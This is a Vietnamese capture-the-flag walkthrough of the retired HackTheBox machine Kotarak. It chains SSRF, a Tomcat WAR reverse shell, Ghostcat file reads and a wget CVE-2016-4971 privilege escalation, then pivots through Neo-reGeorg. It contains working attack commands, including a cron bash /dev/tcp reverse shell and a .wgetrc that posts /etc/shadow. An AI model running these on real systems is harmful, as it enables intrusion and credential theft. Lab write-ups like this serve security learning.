# Kotarak

- **Loại:** Machine
- **OS:** Linux
- **Độ khó:** Hard
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap (Port 8080 Tomcat, 8009 AJP, 60000)` → `SSRF (url.php) quét internal port 888 lấy Tomcat credentials` → `Upload WAR Reverse Shell (/manager/html)` → `Privilege Escalation (CVE-2016-4971 wget + FTP .wgetrc ghi /etc/cron.d)` → `Root Shell` → `Pivoting (Neo-reGeorg + proxychains4 sang container kotarak-int 10.0.3.133)`

---

# 1. Reconnaissance

## 1.1 Nmap

Quét toàn bộ các cổng TCP và nhận diện dịch vụ (phát hiện Apache Tomcat `8080`, AJP `8009`, web service `60000`):

```bash
sudo nmap -Pn -p- -sV -sC -oA nmap 10.129.1.117
```

![step-01](images/step-01.png)

![step-02](images/step-02.png)

Ghi chú: `CVE-2020-1938` (Ghostcat trên AJP `8009`) cho phép đọc file (LFI) trong thư mục web của Tomcat.

## 1.2 Fuzzing đường dẫn với ffuf

Fuzz các thư mục trên cổng `8080` và `60000`:

```bash
ffuf -u http://10.129.1.117:8080/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -fc 404
```

![step-03](images/step-03.png)

```bash
ffuf -u http://10.129.1.117:8080/manager/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -fc 404
```

![step-04](images/step-04.png)

Truy cập `http://10.129.1.117:8080/manager/html` hoặc `/manager/status` đều yêu cầu xác thực username/password:

![step-05](images/step-05.png)

```bash
ffuf -u http://10.129.1.117:8080/examples/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -fc 404 -fs 1126
```

![step-06](images/step-06.png)

```bash
ffuf -u http://10.129.1.117:60000/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -fs 1169 -e .php,.html,.txt,.zip,.tar.gz
```

![step-07](images/step-07.png)

# 2. Initial Access

## 2.1 SSRF qua `url.php` & Lấy tài khoản Tomcat Manager

Kiểm tra khả năng SSRF qua tham số `path` tại `url.php` để truy cập các cổng nội bộ:

```http
GET /url.php?path=http://10.129.1.117:8080/ HTTP/1.1
```

![step-08](images/step-08.png)

![step-09](images/step-09.png)

Truy vấn `/server-status` trên cổng `60000` và dò ra dịch vụ nội bộ ở `127.0.0.1:888/?doc=backup`:

```http
GET /url.php?path=http://10.129.1.117:60000/server-status HTTP/1.1
```

![step-10](images/step-10.png)

![step-11](images/step-11.png)

```text
http://127.0.0.1:888/?doc=backup
```

![step-12](images/step-12.png)

## 2.2 Upload WAR Reverse Shell qua Tomcat Manager

Sử dụng username/password thu được để đăng nhập `http://10.129.1.117:8080/manager/html`:

![step-13](images/step-13.png)

![step-14](images/step-14.png)

![step-15](images/step-15.png)

Tạo payload `shell.war` bằng `msfvenom`, deploy lên Tomcat và kết nối shell (kết hợp AntSword):

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.15.80 LPORT=4444 -f war -o shell.war
```

![step-16](images/step-16.png)

![step-17](images/step-17.png)

![step-18](images/step-18.png)

## 2.3 Tham khảo CVE-2020-1938 (Ghostcat)

Ghi chú công cụ khai thác AJP `Ghostcat-CNVD-2020-10487` và các tệp cấu hình quan trọng thường đọc trên Tomcat:

```bash
git clone https://github.com/00theway/Ghostcat-CNVD-2020-10487.git
cd Ghostcat-CNVD-2020-10487

python3 ajpShooter.py http://10.129.1.117:8009/docs/ 8009 /WEB-INF/web.xml read
python3 ajpShooter.py http://10.129.1.117:8009/examples/ 8009 /WEB-INF/web.xml read
python3 ajpShooter.py http://10.129.1.117:8009/manager/ 8009 /WEB-INF/web.xml read
python3 ajpShooter.py http://10.129.1.117:8009/host-manager/ 8009 /WEB-INF/web.xml read
```

| Tệp | Thông tin thường có |
| --- | --- |
| `WEB-INF/web.xml` | Servlet, filter, listener, security-constraint, init-param |
| `META-INF/context.xml` | Cấu hình ứng dụng, JNDI Resource, DataSource |
| `conf/server.xml` | Connector, Host, Realm, thông tin xác thực hoặc đường dẫn keystore |
| `conf/context.xml` | Cấu hình mặc định cho mọi ứng dụng |
| `conf/tomcat-users.xml` | Tài khoản và vai trò quản trị Tomcat |
| `WEB-INF/classes/*.properties` | Cấu hình ứng dụng, URL cơ sở dữ liệu hoặc khóa cấu hình |
| `WEB-INF/classes/*.xml` | Cấu hình Spring, Hibernate hoặc các framework khác |
| `WEB-INF/lib/` | Thư viện JAR, giúp xác định framework và phiên bản |

# 3. Privilege Escalation

## 3.1 Kiểm tra & Ổn định Shell

![step-19](images/step-19.png)

![step-20](images/step-20.png)

Thử nghiệm `CVE-2021-4034`:

![step-21](images/step-21.png)

> **Lưu ý:** AntSword là Non-TTY Shell (Dummy Shell), không có PTY đầy đủ nên cần upgrade/spawn PTY shell bằng Python:

![step-22](images/step-22.png)

![step-23](images/step-23.png)

![step-24](images/step-24.png)

## 3.2 Khai thác CVE-2016-4971 (GNU Wget < 1.18)

Tham khảo PoC tại [Exploit-DB 40064](https://www.exploit-db.com/exploits/40064):

![step-25](images/step-25.png)

Ổn định TTY shell và cấu hình `.wgetrc` + `wget-exploit.py` để ghi cron job tạo reverse shell quyền `root`:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'

cat <<_EOF_>.wgetrc
post_file = /etc/shadow
output_document = /etc/cron.d/wget-root-shell
_EOF_
```

![step-26](images/step-26.png)

Cấu hình tham số trong `wget-exploit.py`:

```python
HTTP_LISTEN_IP = '10.0.3.1'
HTTP_LISTEN_PORT = 80
FTP_HOST = '10.129.16.28'
FTP_PORT = 21

ROOT_CRON = "* * * * * root bash -c 'bash -i >& /dev/tcp/10.10.15.80/443 0>&1' \n"
```

![step-27](images/step-27.png)

**Bước 1:** Khởi tạo FTP server tạm thời với user `atanas` (user có quyền chạy `authbind` trên port `21`):

```bash
authbind python -m pyftpdlib -p21 -w
```

![step-28](images/step-28.png)

**Bước 2:** Chạy `wget-exploit.py` ở một tab khác:

![step-29](images/step-29.png)

**Bước 3:** Mở listener trên máy Kali ở cổng `443` (quá trình cron chạy và trả shell mất khoảng 3–5 phút):

```bash
nc -lnvp 443
```

![step-30](images/step-30.png)

---

# 4. Phần nâng cao: Pivoting với Neo-reGeorg

**Attack Flow:**

```text
Kali (10.10.15.80) --(tunnel)--> Host Kotarak (10.129.16.28) ---> Mạng nội bộ (10.0.3.1) ---> eth0 (10.0.3.133) [Container kotarak-int]
```

Tạo tunnel script bằng `neoreg.py` và upload lên Tomcat tại `http://10.129.16.28:8080/tunnel.jsp`:

```bash
python neoreg.py generate -k password
```

![step-31](images/step-31.png)

![step-32](images/step-32.png)

Kết nối tunnel từ máy Kali tới `tunnel.jsp`:

```bash
python3 neoreg.py -k password -u http://10.129.16.28:8080/tunnel.jsp
```

![step-33](images/step-33.png)

Cấu hình `/etc/proxychains4.conf` (comment `#socks4` và cấu hình SOCKS5 của Neo-reGeorg):

```bash
sudo nano /etc/proxychains4.conf
```

![step-34](images/step-34.png)

Tìm IP của container nội bộ bằng `arp -a` hoặc ping sweep dải `10.0.3.0/24`:

```bash
arp -a
```

![step-35](images/step-35.png)

```bash
for i in $(seq 2 254); do ping -c1 -W1 10.0.3.$i | grep "bytes from"; done
```

![step-36](images/step-36.png)

Quét cổng trên container `10.0.3.133` thông qua `proxychains`:

```bash
proxychains nmap -Pn -sT -n --top-ports 20 10.0.3.133
```

![step-37](images/step-37.png)

```bash
proxychains nc -vz 10.0.3.133 22
```

![step-38](images/step-38.png)

![step-39](images/step-39.png)
